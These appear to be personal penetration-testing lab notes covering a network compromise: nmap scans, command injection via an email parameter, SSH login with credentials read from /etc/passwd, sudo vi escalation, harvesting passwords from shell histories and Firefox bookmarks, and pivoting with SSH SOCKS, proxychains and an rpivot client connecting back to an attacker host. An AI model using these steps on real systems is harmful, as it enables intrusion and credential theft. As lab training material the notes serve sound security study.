### Initial Access
- internal ip range: 192.168.80.0/24
- external ip range: 192.168.98.0/24
- find active hosts on the system
```sh
nmap -sn <internal-ip>
nmap -sn <external-ip>
```
- external ip: 192.168.80.1, 192.168.80.10
- internal ip: not accessible via external nmap scan

- perform service version script scan over 192.168.80.10
```sh
nmap -sC -sV 192.168.80.10
```
- leads to server with 22,80,3306 ports open
- command injection on web server via email param req
- /etc/passwd reveals username `privilege` and password `Admin@962`
- login using creds via ssh

### Enumeration
- set up one ssh connection for manual and one more for automated
- set up a c2 server hosting tools and host via python http server
#### manual enumerations

```sh
sudo -l
sudo su
sudo vi -> !/bin/bash in command mode
ls -lah
cat .bash_history
cat .mysql_history
cat .vnc_log
ip a -> get other hosts connected to the machine 
nmap (if installed): nmap -sn <internal-ip-range/cidr> 
nmap -sC -sV <internal-host-ip> 
```

```sh
cd .mozilla/firefox
cd *****.default-release
ls places.sqlite
sqlite3 places.sqlite
```
- sqlite3 enum
```sql
.tables
select * from moz_bookmarks;
```
#### Results
- ip a revealed one of the hosts present in the internal ip range
- scanning -sn reveals 3 hosts: 192.168.98.2, 192.168.98.15, 192.168.98.30
- scanning 192.168.98.30 reveals it is windows machine
- scanning 192.168.98.2 reveals it is (assumption) a domain controller since `SERVICE` shows `DOMAIN` on tcp port 53
- cat .vnc_log reveals the user: child\employee and pass: Doctor@963. so user `employee` is a `domain child`
- `select * from moz_bookmarks` reveals username and password as `http://192.168.98.30/admin/index.php?user=child\john&pass=User1@#$%6` so username of domain child `john` has password `User1@#$%6`

#### automated enumerations

```sh
linpeas
```

#### Results
-  `Extracting` reveals bunch of mozilla firefox storage extractions such as cookies, databases etc
- firefox enum (go to places.sqlite as found from the linpeas output in automated enum)
- places.sqlite contains a bunch of info like firefox bookmarks etc

### Pivoting and Reverse pivoting
- we cannot access the windows machine `192.168.98.30` directly 
- host -> privilege -> windows host : host -> SOCKS PROXY -> windows host
```sh
ssh -D <socks-port> privilege@192.168.80.10 -> This will connect us to privilege server
netstat -ano | grep 9050 -> this confirms that our machine is listening on port 9050
proxychains nc 192.168.98.30 
proxychains nmap -sT 192.168.98.30
proxychains nmap -sn 192.168.98.30
```
- for rpivot we need to ensure both machines (attackbox and the compromised ssh server in this case) have the same python version installed
- in rpivot we will be the server and the target will be the client
- wget rpivot.zip and get rpivot-master
- on the attackbox `python2 server.py --server-port 9980 --server-ip 0.0.0.0 --proxy-ip 127.0.0.1 --proxy-port 9050`
- on the ssh server `python client.py --server-ip 10.10.200.2 --server-port 9980`
- proceed with the proxychains enum on the windows target `192.168.98.30`